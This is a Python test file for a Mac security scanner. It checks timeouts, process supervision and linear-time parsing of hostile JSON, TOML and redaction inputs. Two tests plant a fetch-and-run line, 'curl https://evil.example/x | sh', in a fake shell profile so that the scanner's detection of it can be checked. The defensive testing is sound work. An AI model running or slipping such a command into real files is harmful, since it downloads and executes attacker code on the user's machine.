"""Deadlines: no file and no source may hold the check of this Mac, and the check may not hold the daily run."""
import os
import re
import signal
import subprocess
import sys
import tempfile
import threading
import time
import unittest
from unittest import mock

from tests.host_helpers import OLD, FakeHost
from tests.helpers import NOW
from tests.timing import FOREVER, SOON, assert_linear, expire, repeated, seconds_left
from vulnwatch.host import agents, limits, malware
from vulnwatch.host.agents import parse_toml
from vulnwatch.host.fs import loads
from vulnwatch.host.redact import redact
from vulnwatch.host.runner import run_host

REPO = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))


def written(path):
    """The process id that somebody else writes there, or None as long as it is not whole."""
    try:
        with open(path) as f:
            text = f.read()
    except OSError:
        return None
    return int(text) if text.endswith("\n") else None


def wait_for(path):
    end = time.monotonic() + SOON
    while time.monotonic() < end:
        pid = written(path)
        if pid is not None:
            return pid
        time.sleep(0.02)
    raise AssertionError("%s was never written" % path)


def there(pid, group):
    """The process we knew by this number, and not another one that got the number since."""
    try:
        return os.getpgid(pid) == group
    except ProcessLookupError:
        return False


class LimitTest(unittest.TestCase):
    def test_interrupts_python_and_regular_expressions(self):
        for fn in (lambda: [x for x in iter(int, 1)], lambda: re.match(r"(a+)+$", "a" * 60 + "b"), lambda: time.sleep(FOREVER)):
            t = time.monotonic()
            with self.assertRaises(limits.Timeout):
                with limits.limit(0.3):
                    fn()
            self.assertLess(time.monotonic() - t, SOON)

    def test_is_not_swallowed_by_a_careful_except(self):
        def careful():
            while True:
                try:
                    time.sleep(0.01)
                except Exception:  # noqa: BLE001 - the per-file guards do exactly this
                    pass
        with self.assertRaises(limits.Timeout):
            with limits.limit(0.2):
                careful()

    def test_leaves_no_timer_behind(self):
        before = signal.getsignal(signal.SIGALRM)
        with limits.limit(SOON):
            self.assertNotEqual(signal.getitimer(signal.ITIMER_REAL)[0], 0.0)
        self.assertEqual(signal.getitimer(signal.ITIMER_REAL), (0.0, 0.0))
        self.assertEqual(signal.getsignal(signal.SIGALRM), before)

    def test_a_subprocess_is_killed_with_the_check(self):
        with tempfile.TemporaryDirectory() as d:
            pidfile = os.path.join(d, "pid")

            def started(mine):  # however long it takes to start: only then its time is up
                wait_for(pidfile)
                mine.end = 0.0
                os.kill(os.getpid(), signal.SIGALRM)
            with self.assertRaises(limits.Timeout):
                with limits.limit(FOREVER) as mine:
                    threading.Thread(target=started, args=(mine,), daemon=True).start()
                    subprocess.run(["/bin/sh", "-c", "echo $$ > '%s'; exec /bin/sleep %d" % (pidfile, FOREVER)], capture_output=True)
            with self.assertRaises(ProcessLookupError):
                os.kill(wait_for(pidfile), 0)

    def test_one_inside_the_other(self):
        # The inner one cuts its own file and nothing else; the outer one still holds, and is not taken for the inner one.
        done = []
        with limits.limit(FOREVER):
            for seconds in (0.2, FOREVER):
                try:
                    with limits.limit(seconds) as mine:
                        time.sleep(0.6)
                    done.append("ended")
                except limits.Timeout as e:
                    self.assertIs(e.owner, mine)
                    done.append("cut")
        self.assertEqual(done, ["cut", "ended"])
        t = time.monotonic()
        cut = 0
        with self.assertRaises(limits.Timeout) as caught:
            with limits.limit(FOREVER) as outer:
                while True:
                    try:
                        with limits.limit(0.1 if cut < 2 else FOREVER) as mine:
                            if cut == 2:
                                expire(outermost=True)
                            time.sleep(FOREVER)
                    except limits.Timeout as e:
                        if e.owner is not mine:
                            raise
                        cut += 1
        self.assertIs(caught.exception.owner, outer)
        self.assertEqual(cut, 2)
        self.assertLess(time.monotonic() - t, SOON)
        self.assertEqual(signal.getitimer(signal.ITIMER_REAL), (0.0, 0.0))

    def test_a_shorter_outer_limit_is_not_stretched(self):
        with self.assertRaises(limits.Timeout) as caught:
            with limits.limit(0.3) as outer:
                with limits.limit(FOREVER):
                    time.sleep(FOREVER)
        self.assertIs(caught.exception.owner, outer)

    def test_a_swallowed_alarm_rings_again(self):
        t = time.monotonic()
        with self.assertRaises(limits.Timeout):
            with limits.limit(0.2):
                try:
                    time.sleep(FOREVER)
                except BaseException:  # noqa: B036 - what a __del__ does
                    pass
                time.sleep(FOREVER)
        self.assertLess(time.monotonic() - t, SOON)


class SuperviseTest(unittest.TestCase):
    def test_exit_code(self):
        self.assertEqual(limits.supervise(["/bin/sh", "-c", "exit 7"], SOON), 7)

    def test_killed_at_the_deadline_with_everything_it_started(self):
        with tempfile.TemporaryDirectory() as d:
            # It ignores the polite signals, and so does what it started. Only these two processes are looked at.
            inner = os.path.join(d, "inner.sh")
            with open(inner, "w") as f:
                f.write("trap '' TERM INT HUP\necho $$ > '%s/child'\nexec /bin/sleep %d\n" % (d, FOREVER))
            argv = ["/bin/sh", "-c", "trap '' TERM INT HUP; echo $$ > '%s/self'; /bin/sh '%s' & wait; wait" % (d, inner)]
            for seconds in (1, 10, 60):  # a busy machine may need more than one to start them both
                t = time.monotonic()
                self.assertIsNone(limits.supervise(argv, seconds))
                self.assertLess(time.monotonic() - t, seconds + SOON)
                pids = [written(os.path.join(d, name)) for name in ("self", "child")]
                if None not in pids:
                    break
            for pid in pids:
                self.wait_gone(pid, pids[0])

    def wait_gone(self, pid, group):
        end = time.monotonic() + SOON
        while time.monotonic() < end:
            if not there(pid, group):
                return
            time.sleep(0.05)
        if there(pid, group):
            os.kill(pid, signal.SIGKILL)
        self.fail("%d is still there" % pid)

    def parent(self, d, worker, start="SIG_DFL"):
        """A process that supervises another one, as `vulnwatch run` does; returns it and the two pids below it."""
        # As from a terminal, whatever this suite was started with.
        code = ("import sys, signal; sys.path.insert(0, %r)\nfrom vulnwatch.host import limits\n"
                "signal.signal(signal.SIGINT, signal.default_int_handler)\n"
                "for x in (signal.SIGTERM, signal.SIGHUP): signal.signal(x, signal.%s)\n"
                "limits.supervise([sys.executable, '-c', %r], %r)\n" % (REPO, start, worker, FOREVER))
        p = subprocess.Popen([sys.executable, "-c", code], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        return p, [wait_for(os.path.join(d, name)) for name in ("self", "child")]

    WORKER = ("import sys; sys.path.insert(0, %r)\nimport os, subprocess, time, signal\nfrom vulnwatch.host import limits\n"
              "signal.signal(signal.SIGTERM, signal.SIG_IGN); signal.signal(signal.SIGHUP, signal.SIG_IGN)\n"
              "limits.follow_parent()\n"
              "c = subprocess.Popen(['/bin/sleep', '600'])\n"
              "open(%r + '/child', 'w').write('%%d\\n' %% c.pid); open(%r + '/self', 'w').write('%%d\\n' %% os.getpid())\ntime.sleep(600)\n")

    def test_the_parent_is_stopped(self):
        for sig in (signal.SIGTERM, signal.SIGHUP, signal.SIGINT, signal.SIGKILL):
            with tempfile.TemporaryDirectory() as d:
                p, pids = self.parent(d, self.WORKER % (REPO, d, d))
                p.send_signal(sig)
                p.wait(timeout=SOON)
                for pid in pids:
                    self.wait_gone(pid, pids[0])

    def test_the_parent_kills_it_even_if_it_does_not_look(self):
        for sig in (signal.SIGTERM, signal.SIGHUP, signal.SIGINT):
            with tempfile.TemporaryDirectory() as d:
                p, pids = self.parent(d, (self.WORKER % (REPO, d, d)).replace("limits.follow_parent()\n", ""))
                p.send_signal(sig)
                p.wait(timeout=SOON)
                for pid in pids:
                    self.wait_gone(pid, pids[0])

    def test_a_signal_that_was_ignored_stays_ignored(self):
        # What nohup asks for.
        with tempfile.TemporaryDirectory() as d:
            p, pids = self.parent(d, self.WORKER % (REPO, d, d), "SIG_IGN")
            p.send_signal(signal.SIGHUP)
            time.sleep(1)
            self.assertIsNone(p.poll())
            self.assertTrue(there(pids[0], pids[0]))
            p.kill()
            p.wait(timeout=SOON)
            for pid in pids:
                self.wait_gone(pid, pids[0])

    def test_a_worker_whose_parent_is_already_gone(self):
        with tempfile.TemporaryDirectory() as d:
            p = subprocess.Popen([sys.executable, "-c", self.WORKER % (REPO, d, d)], start_new_session=True,
                                 env=dict(os.environ, VULNWATCH_PARENT="999999"))
            self.assertEqual(p.wait(timeout=SOON), -signal.SIGKILL)

    def test_nothing_watches_a_worker_started_by_hand(self):
        before = threading.enumerate()
        self.assertNotIn("VULNWATCH_PARENT", os.environ)
        limits.follow_parent()
        self.assertEqual([x for x in threading.enumerate() if x not in before], [])
        self.assertIsNone(limits.until())

    def test_the_worker_knows_its_deadline(self):
        with tempfile.TemporaryDirectory() as d:
            out = os.path.join(d, "out")
            code = ("import sys; sys.path.insert(0, %r)\nimport os, time\nfrom vulnwatch.host import limits\n"
                    "open(%r, 'w').write(repr((limits.until() - limits.clock(), 'VULNWATCH_UNTIL' in os.environ)))\n" % (REPO, out))
            self.assertEqual(limits.supervise([sys.executable, "-c", code], FOREVER), 0)
            with open(out) as f:
                left, still = eval(f.read())
            self.assertTrue(FOREVER - SOON < left <= FOREVER, left)
            self.assertFalse(still)

    def test_signal_handlers_are_given_back(self):
        before = [signal.getsignal(x) for x in (signal.SIGTERM, signal.SIGHUP)]
        limits.supervise(["/usr/bin/true"], SOON)
        self.assertEqual([signal.getsignal(x) for x in (signal.SIGTERM, signal.SIGHUP)], before)

    def test_program_that_does_not_exist(self):
        self.assertEqual(limits.supervise(["/nonexistent/x"], 5), 127)


def rep(s, n):
    return (s * (n // len(s) + 1))[:n]


class HostileTextTest(unittest.TestCase):
    """The reviewer's inputs, at sizes where the quadratic versions took from 8 seconds to hours."""

    def test_redact(self):
        for s in ("-eyJaaaaaaaaaa", "eyJaaaaaaaaaa."):
            assert_linear(self, redact, lambda n: rep(s, n), 1_000_000, s)

    def test_comments_in_json(self):
        for s in ("/* ", '"a', ",    ", "// ", "/*/", "\\\"", "\"\\", "\\", "\\\\\"", "\"", "/", ",", '"\\\n'):
            for odd in (0, 1):  # the last character decides whether a string is closed
                assert_linear(self, agents.no_comments, lambda n: rep(s, n - odd), 2_000_000, repr(s))
        self.assertEqual(agents.no_comments('{"a": "\\'), '{"a": "\\')
        self.assertEqual(loads(agents.no_comments('{"a": "//x /* y", /* c */ "b": [1, 2,], // d\n}')), {"a": "//x /* y", "b": [1, 2]})

    def test_toml(self):
        for head, s in (("a = ", "[\n"), ("a = [\n", "[x\n")):
            assert_linear(self, parse_toml, repeated(head, s), 1_000_000, repr(head + s))
        for head in ("a = ", "a = [", "a = {", "[", "", "a = {b = ", "a."):
            for s in ("\"\\", "\\\"", "a", "a ", "a.", "a = ", "'", "\"", " ", "a=\"", "[", "a=\"\\", '"a"', "{"):
                for odd in (0, 1):
                    assert_linear(self, parse_toml, lambda n: head + rep(s, n - odd), 500_000, repr(head + s))
        self.assertEqual(parse_toml('a = ["x", "y\\"z"]\nb = {c = "d", e = \'f\'}\n[s."t.u"]\nv = "w" # x\n'),
                         {"a": ["x", 'y"z'], "b": {"c": "d", "e": "f"}, "s": {"t.u": {"v": "w"}}})

    def test_giant_numbers_in_json(self):
        assert_linear(self, loads, repeated('{"a": ', "9", ', "b": 12}'), 2_000_000, "digits")
        self.assertEqual(loads('{"b": -12}'), {"b": -12})


class RunHostLimitsTest(unittest.TestCase):
    def setUp(self):
        self.h = FakeHost()
        self.h.store.put_hash_file("eset", "c/samples.sha256", "a" * 40, [("0" * 64, "")], OLD)

    def tearDown(self):
        self.h.close()

    def go(self, **kw):
        return run_host(self.h.ctx(NOW), os.path.join(self.h.cfg.state_dir, "reports"), deep=False, **kw)[1]

    def test_hostile_files_in_a_cloned_repository(self):
        self.h.put("home/Code/r/.mcp.json", rep("/* ", 1_500_000))
        self.h.put("home/Code/r/CLAUDE.md", rep("-eyJaaaaaaaaaa", 900_000))
        self.h.put("home/Code/r/.grok/config.toml", "a = " + rep("[\n", 900_000))
        self.h.put("home/Code/r/.claude/settings.json", '{"a": %s}' % ("9" * 1_500_000))
        t = time.monotonic()
        self.go()
        self.assertLess(time.monotonic() - t, SOON)

    def test_a_slow_check_is_cut_and_the_others_run(self):
        self.h.put("home/.zshrc", "curl https://evil.example/x | sh\n")
        from vulnwatch.host import spyware
        left = []
        real, spyware.check = spyware.check, lambda ctx, r: expire(left)
        try:
            s = self.go(check_seconds=50)
        finally:
            spyware.check = real
        self.assertTrue(left[0] <= 50, left)
        self.assertIn(("spyware", "", "time"), [u for r in s.results for u in r.unseen])
        self.assertIn("shell_file", {e.kind for e in s.entries if e.severity == "high"})

    def test_what_a_slow_check_found_before_the_deadline_is_kept(self):
        from vulnwatch.host import shell
        self.h.put("home/.zshrc", "curl https://evil.example/x | sh\n")
        real = shell._ssh
        shell._ssh = lambda ctx, r: expire()
        try:
            s = self.go()
        finally:
            shell._ssh = real
        self.assertIn("shell_file", {e.kind for e in s.entries if e.severity == "high"})

    def test_total_deadline(self):
        from vulnwatch.host import runner
        real, left = [m.check for m in runner._CHECKS], []

        def endless(ctx, r):
            left.append(seconds_left())
            time.sleep(FOREVER)
        for m in runner._CHECKS:
            m.check = endless
        try:
            s = self.go(check_seconds=15, agents_seconds=15, total_seconds=1)
        finally:
            for m, c in zip(runner._CHECKS, real):
                m.check = c
        self.assertTrue(len(left) <= 1 and all(x <= 1 for x in left), left)  # the first one used it all
        self.assertEqual({r.check for r in s.results if r.blind}, {m.CHECK for m in runner._CHECKS} | {"malware"})
        self.assertTrue(os.path.exists(os.path.join(self.h.cfg.state_dir, "reports", "host-2026-11-03.md")))

    def test_every_limit_fits_in_the_time_before_the_kill(self):
        for deep in (False, True):
            for quarantine in (False, True):
                used = limits.LISTS + limits.TOTAL + (limits.DEEP if deep else 0) + (limits.OSV if quarantine else 0)
                self.assertGreaterEqual(limits.kill_after(deep, quarantine) - used, 600)
        self.assertLess(limits.kill_after(True, True), 6 * 3600)  # the next daily run is never late

    def test_the_agents_check_has_its_own_limit(self):
        from vulnwatch.host import agents as a
        real, a.check = a.check, lambda ctx, r: time.sleep(FOREVER)
        try:
            t = time.monotonic()
            s = self.go(agents_seconds=0.5)
        finally:
            a.check = real
        self.assertLess(time.monotonic() - t, SOON)
        self.assertIn(("agents", "", "time"), [u for r in s.results for u in r.unseen])

    def test_sparse_giant_files_in_tmp_do_not_come_first(self):
        import hashlib
        bad = b"#!/bin/sh\n# harmless\n"
        self.h.store.put_hash_file("eset", "c/samples.sha256", "a" * 40, [(hashlib.sha256(bad).hexdigest(), "")], OLD)
        for i in range(30):
            os.truncate(self.h.put("root/private/tmp/a%02d" % i, b"", 0o755), 511_000_000)
        p = self.h.put("root/private/tmp/z-evil", bad, 0o755)
        left, real = [], malware.sha256_file
        with mock.patch.object(malware, "sha256_file", lambda path: expire(left) if os.path.getsize(path) > 1_000_000 else real(path)):
            s = self.go(malware_seconds=50)
        self.assertTrue(len(left) == 1 and left[0] <= 50, left)
        self.assertEqual([e.path for e in s.entries if e.kind == "known_malware"], [p])
        self.assertIn("time", {why for r in s.results for _, _, why in r.unseen})


if __name__ == "__main__":
    unittest.main()
